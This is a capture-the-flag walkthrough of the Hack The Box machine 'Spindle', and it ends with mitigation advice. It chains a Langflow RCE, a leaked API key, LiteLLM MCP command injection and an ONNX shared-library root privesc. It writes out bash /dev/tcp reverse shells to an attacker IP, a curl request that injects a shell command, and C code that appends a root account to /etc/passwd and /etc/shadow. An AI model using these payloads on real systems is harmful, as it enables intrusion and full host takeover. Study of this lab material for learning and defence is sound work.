# HTB "Spindle" — Full Walkthrough

**Author:** pytha90ras
**Category:** AI/LLM Infrastructure → Unauthenticated RCE → SSRF-Adjacent Pivot → Authenticated RCE → Native Library Load Privesc
**Chain:** Langflow Unauthenticated RCE (CVE-2026-9198) → Container Env Leak → LiteLLM Proxy Pivot → LiteLLM MCP stdio RCE (CVE-2026-42271) → Host Escape → Writable Model Manifest → `register_custom_ops_library()` Native Code Load → Root

> A note on how this one was solved: recon, the Langflow foothold, container breakout, and the full root privesc chain were all found and built independently. Two public writeups were checked along the way — one whose table of contents (visible without paying for the full content) named CVE-2026-40217 and CVE-2026-42271 as candidate host-escape vectors, and another whose tags named CVE-2026-42271 and "ONNX" as the privesc mechanism. Those names pointed research in the right direction before the actual exploitation — building the working MCP stdio payload, tracing the systemd path unit, finding the writable manifest, and compiling the malicious shared library — was done independently. A public PoC repo for CVE-2026-42271 was also pulled down afterward purely to cross-check the hand-built exploit payload, not to originally discover the vulnerability.
Replace every IP, API key, and port below with your own.

---

## 0. Recon — Nmap

```bash
nmap -p22,80 -sCV -vvv 10.129.32.105
```

Only **22 (OpenSSH 10.2p1 Ubuntu)** and **80 (nginx 1.28.3 Ubuntu)** open.

---

## 1. Web Enumeration

```bash
gobuster dir -u http://spindle.htb/ -w /usr/share/wordlists/dirb/common.txt --exclude-length 1142
```

Found `/docs`, `/favicon.ico`, `/health`. `/docs` turned out to be a Swagger/FastAPI-style docs page listing a long set of API routes — among them, `/api/v1/version`:

```bash
curl http://spindle.htb/api/v1/version
```
```json
{"version":"1.10.0","main_version":"1.10.0","package":"Langflow"}
```

A specific, niche self-hosted app with a version number is always worth checking against public exploit databases before anything manual — did that next.

---

## 2. Foothold — Langflow CVE-2026-9198

Langflow 1.10.0 is vulnerable to **CVE-2026-9198**, an unauthenticated RCE. Set up a listener:

```bash
nc -lnvp 4443
```

Encoded the reverse shell:
```bash
echo 'bash -i >& /dev/tcp/10.10.17.16/4443 0>&1;' | base64
```

Ran the public PoC against the target with the encoded payload, and caught a shell.

---

## 3. Container Detection

```bash
cat /proc/1/cgroup       # empty — cgroup v2 on this box, not a reliable signal here
ls -id /                 # high inode value — strong indicator of a container
ls -al /                 # .dockerenv present
```

`/proc/1/cgroup` came back empty, which is expected on a cgroup v2 system (unified hierarchy) and isn't a reliable container signal here — the inode check and `.dockerenv` presence were the signals that actually confirmed it.

Confirmed: inside a stripped-down container (no `ps`, `ss`, `netstat`, `sudo` available).

---

## 4. Breaking Out — Environment Variable Leak

```bash
env
```

Among a long list of variables, two stood out:

```
OPENAI_API_KEY=sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872
OPENAI_API_BASE=http://172.17.0.1:4000/v1
```

`172.17.0.1` is the default Docker bridge gateway — Langflow was configured to send its "OpenAI" traffic to a service on the **host**, not the real OpenAI API. That's the pivot point out of the container.

### 4.1 Dead End — The Chat Model Itself

```bash
curl http://172.17.0.1:4000/v1/models -H "Authorization: Bearer <key>"
```
Returned a single model, `internal-knowledge`. Querying it directly for "its system prompt" or any stored secrets just produced incoherent, hallucinated text — further digging (`/model/info`) showed it's backed by a tiny `distilgpt2` model served by a small Flask app on `127.0.0.1:11434`. Not a real data source; abandoned this angle.

### 4.2 Dead End — Decrypting Stored Langflow Credentials

Found a Fernet `secret_key` cached by Langflow and a `Credential`-type encrypted value in `langflow.db`. Decryption failed (`InvalidToken`) even with correct padding/logic (verified against a known demo vector) — the cache file was likely stale relative to the encrypted value due to a container restart. Moot anyway: the same `OPENAI_API_KEY` was already sitting in plaintext in `env`.

### 4.3 Dead End — LiteLLM Admin Routes

```bash
curl "http://172.17.0.1:4000/key/info?key=<key>" -H "Authorization: Bearer <key>"
```
Returned `"Database not connected"` — this deployment has no Postgres backend, so the entire virtual-key/admin API surface (`/key/*`, `/user/*`, `/team/*`) was unusable.

### 4.4 Dead End (Partially Useful) — SSRF via `/rag/ingest`

LiteLLM's `/rag/ingest` endpoint fetches a given `file_url` server-side. Confirmed real SSRF — different hosts/ports gave different error signatures, enough to fingerprint what else was reachable (an internal Ollama-compatible Flask app on `127.0.0.1:11434`; nothing new on a loopback port 80 scan beyond the same public nginx). However, every request structurally always lands on `{api_base}/embeddings` regardless of path tricks (fragments, traversal) — useful as a port scanner, not as a content-exfiltration channel.

---

## 5. Fingerprinting the Pivot — LiteLLM

```bash
curl http://172.17.0.1:4000/ 
```
Response HTML referenced `/openapi.json` (standard FastAPI/Swagger convention):

```bash
curl http://172.17.0.1:4000/openapi.json -H "Authorization: Bearer <key>" \
  | python3 -c "import json,sys; print(json.load(sys.stdin)['info'])"
```
```
{'title': 'LiteLLM API', ..., 'version': '1.83.3'}
```

LiteLLM 1.83.3 — worth checking against public CVEs, especially since a version-specific CVE brought us here in the first place.

---

## 6. Host Escape — LiteLLM CVE-2026-42271

LiteLLM 1.83.3 is vulnerable to **CVE-2026-42271**: `POST /mcp-rest/test/connection` and `POST /mcp-rest/test/tools/list` accept a full MCP server config, including `command`/`args`/`env` for the stdio transport, and spawn it as a raw subprocess — gated only by holding *any* valid proxy API key, no role check required. The leaked `OPENAI_API_KEY` qualifies.

Built the payload by pulling the exact request schema first:

```bash
curl http://172.17.0.1:4000/openapi.json -H "Authorization: Bearer <key>" \
  | python3 -c "
import json,sys
spec = json.load(sys.stdin)
print(json.dumps(spec['components']['schemas']['NewMCPServerRequest'], indent=2))
"
```

Confirmed `transport: stdio` requires a non-empty `args`. Fired the reverse shell:

```bash
curl -s -X POST http://172.17.0.1:4000/mcp-rest/test/connection \
  -H "Authorization: Bearer sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872" \
  -H "Content-Type: application/json" \
  -d '{"transport":"stdio","command":"/bin/bash","args":["-c","bash -i >& /dev/tcp/10.10.17.16/4443 0>&1 &"],"env":{}}'
```

The response always reports `"Failed to connect to MCP server"` — expected, since the spawned process doesn't speak the MCP protocol the endpoint is waiting for. The command still executes before that failure is reported.

Caught a shell as **`litellm`** (uid 1001) — confirmed this is a genuine host user, not another container, via:

```bash
ss -tlnp   # LiteLLM itself listed as PID owner on 172.17.0.1:4000
```
Port-scanning `127.0.0.1` vs `172.17.0.1` from inside this shell gave byte-identical results across every port tested — confirming LiteLLM runs natively on the host, not inside its own container.

> Cross-checked this exploit afterward against a public PoC script for the same CVE — same endpoint, same payload shape, same reverse-shell construction. One detail worth keeping for future (containerized) LiteLLM targets: the PoC notes the MCP Python SDK builds the subprocess's environment via `get_default_environment()` rather than inheriting the parent process's env, so reading `/proc/1/environ` is the workaround to recover a master key from a containerized deployment's PID 1. Not applicable here since LiteLLM runs on the host, not as PID 1.

---

## 7. Enumerating the Host for Privesc

```bash
ls /etc/passwd | grep -v nologin
```
Three real accounts: `root`, `spindle` (uid 1000, runs Langflow), `litellm` (uid 1001, runs the LiteLLM proxy). `litellm` has no sudo rights.

Rather than the usual SUID/cron/kernel checks, went straight for scheduled/triggered units:

```bash
systemctl list-units --type=path --all --no-pager
```
```
spindle-model-loader.path  loaded  active  waiting  Watch Spindle model manifests
```

```bash
systemctl cat spindle-model-loader.path
systemctl cat spindle-model-loader.service
systemctl cat spindle-model-server.service
```

This revealed the full chain:
- `spindle-model-loader.path` watches `/var/lib/spindle/models/current/manifest.json` for `PathChanged`
- On change, it triggers `spindle-model-loader.service` — a oneshot with no `User=` override (runs as **root** by default) whose only job is `systemctl restart spindle-model-server.service`
- `spindle-model-server.service` itself runs explicitly as `User=root`, executing `/opt/spindle/model-loader/model_server.py`

Writing to that manifest file, as an unprivileged user, triggers a **root process restart**.

---

## 8. Tracing the Vulnerable Code

```bash
cat /opt/spindle/model-loader/model_server.py
cat /opt/spindle/model-loader/load_model.py
```

The relevant section of `_load()`:

```python
for relative in manifest.get("custom_ops", []):
    library = (PACKAGE / relative).resolve()
    if not inside(library):
        raise SystemExit("custom op path escapes package")
    opts.register_custom_ops_library(str(library))
```

`register_custom_ops_library()` is an ONNX Runtime API that performs a raw `dlopen()` on the given path — intended for loading legitimate custom ONNX operators, but it will load and initialize **any** valid shared library. The `inside()` check only verifies the path stays within `PACKAGE` (`/var/lib/spindle/models/current/`) — it does nothing to verify that everything inside that directory is actually trustworthy. The vulnerability isn't a bug in this check; it's that the check conflates "stays inside this directory" with "safe to load as root," without accounting for who can write to that directory.

```bash
ls -al /var/lib/spindle/models/
ls -al /var/lib/spindle/models/current/manifest.json
```
```
drwxrwx--- 2 litellm litellm 4096 ... current
-rw-r--r-- 1 litellm litellm  344 ... manifest.json
```

Both the directory and the manifest are owned by `litellm:litellm` — fully writable by the exact low-privileged user that only needs read access to consume the model.

---

## 9. Exploiting It — Shared Library Constructor

Shared libraries can execute code at load time via `__attribute__((constructor))`, with no explicit call required — this runs before ONNX Runtime even validates whether the library is a legitimate custom-op implementation.

```c
#include <stdlib.h>
__attribute__((constructor))
void pwn(void) {
    system("echo 'update:$y$j9T$<your_mkpasswd_hash>:20784:0:99999:7:::' >> /etc/shadow");
    system("echo 'update:x:0:0:root:/root:/bin/bash' >> /etc/passwd");
}
```

Generated a password hash first:
```bash
mkpasswd -m yescrypt
```

Compiled it directly into the writable model directory:
```bash
gcc -shared -fPIC -o /var/lib/spindle/models/current/update.so /tmp/update.c
```

Edited the manifest to reference it:
```json
{
  "name": "spindle-distilgpt2",
  "format": "onnx",
  "model": "model.onnx",
  "source": "SmolLM2-135M-Instruct",
  "revision": "patched-no-kv-cache",
  "runtime": "onnxruntime",
  "inputs": {
    "input_ids": [[1, 5765, 28, 318, 257]],
    "attention_mask": [[1, 1, 1, 1, 1]],
    "position_ids": [[0, 1, 2, 3, 4]]
  },
  "custom_ops": ["update.so"]
}
```

Saving this triggers the full chain immediately: path unit fires → oneshot restart (as root) → `model_server.py` reloads → `register_custom_ops_library("update.so")` → `dlopen()` → constructor runs as root.

```bash
sleep 3
cat /etc/passwd | tail -1
```
```
update:x:0:0:root:/root:/bin/bash
```

---

## 10. Root

```bash
su update
# password: <the one used with mkpasswd>
whoami
# root
cat /root/root.txt
```

---

## 11. Vulnerabilities Found & How They Could Have Been Prevented

### 1. Unauthenticated RCE in Langflow (CVE-2026-9198)
**Root cause:** A known, unpatched RCE in Langflow 1.10.0, reachable without any authentication.

**Mitigation:** Keep self-hosted AI tooling patched against known CVEs — the fix for this issue was already public. Don't expose Langflow's management/build surface directly to untrusted networks.

### 2. Secrets Leaked via Container Environment Variables
**Root cause:** A LiteLLM proxy API key and its base URL were set as plain environment variables inside the Langflow container, readable by anyone who achieves any code execution inside it.

**Mitigation:** Use a secrets manager or mounted secret files with restrictive permissions rather than environment variables for credentials passed into containers; environment variables are trivially readable by any process or shell running inside that container.

### 3. Internal Admin Service Reachable from a Compromised Workload Container
**Root cause:** The LiteLLM proxy, a privileged internal service, was reachable over the Docker bridge from a workload container (Langflow) that had no legitimate reason to reach its administrative API surface.

**Mitigation:** Network-segment internal management services away from workload containers that only need to consume a narrow, specific API (e.g., chat completions) — not reach the full proxy management surface.

### 4. Authenticated Command Injection in LiteLLM (CVE-2026-42271)
**Root cause:** LiteLLM's MCP stdio test endpoints spawned user-supplied commands as real subprocesses, gated only by possessing *any* valid API key, with no privilege/role check and no sandboxing of the spawned process.

**Mitigation:** Patch to a fixed LiteLLM version. More generally: any endpoint that spawns subprocesses based on user input needs both strict allow-listing of what can be executed and a privilege check well beyond "holds a valid key" — a low-privilege API key should not be equivalent to host code execution.

### 5. Root-Owned Service Trusting a Directory Writable by an Unprivileged Account
**Root cause:** `model_server.py` ran as root and treated the entire contents of `/var/lib/spindle/models/current/` as trusted native code to load via `register_custom_ops_library()`, but that directory was owned and fully writable by the unprivileged `litellm` service account.

**Mitigation:** Never run a privileged process that loads native code (`dlopen`, custom ONNX ops, plugins, etc.) from a directory writable by a lower-privileged account. If a service account needs to supply model files, separate "files this account can write" from "files the privileged loader trusts" — e.g., a staging directory with a separate, privileged promotion/validation step before anything reaches the directory the root process actually reads from.

### 6. Automatic, Unauthenticated-to-the-Trigger Privileged Restart
**Root cause:** A systemd path unit watched a file writable by an unprivileged account and, on any change, automatically triggered a restart of a root-owned service with no validation step in between.

**Mitigation:** If a privileged service must reload configuration automatically, validate the new configuration's integrity (e.g., a signature check, or requiring the write to come through a privileged helper) before acting on a filesystem change triggered by a lower-privileged account.

---

## Summary Chain

```
Recon (nmap: 22, 80 open)
      ↓
Gobuster → /docs → /api/v1/version → Langflow 1.10.0
      ↓
CVE-2026-9198 (unauth RCE) → foothold inside container
      ↓
Container detection (inode / .dockerenv; /proc/1/cgroup unreliable on cgroup v2)
      ↓
env → OPENAI_API_KEY + OPENAI_API_BASE (172.17.0.1:4000) leaked
      ↓
Dead ends: toy chat model / Fernet decrypt / DB-less admin routes / capped SSRF
      ↓
/openapi.json → LiteLLM 1.83.3 identified
      ↓
CVE-2026-42271 (MCP stdio RCE, key-gated only) → shell as host user `litellm`
      ↓
Confirmed real host escape (identical port-scan results via 127.0.0.1 vs 172.17.0.1)
      ↓
systemctl list-units --type=path → spindle-model-loader.path found
      ↓
Traced path unit → oneshot (root) → spindle-model-server.service (root)
      ↓
model_server.py → register_custom_ops_library() loads attacker-writable manifest path
      ↓
Writable /var/lib/spindle/models/current/ (litellm:litellm) confirmed
      ↓
Malicious .so with constructor compiled + manifest.json custom_ops edited
      ↓
PathChanged trigger → auto restart as root → dlopen() → constructor runs as root
      ↓
New root-equivalent account created → root flag
```

---

*Writeup by [pytha90ras](https://github.com/pytha90ras) — feel free to fork, adapt, or point out anything I got wrong. Recon through full exploitation were solved independently; the names of the host-escape and privesc CVEs involved were confirmed by checking two other public writeups' visible metadata (a table of contents and a set of tags) before researching and building the actual exploits.*
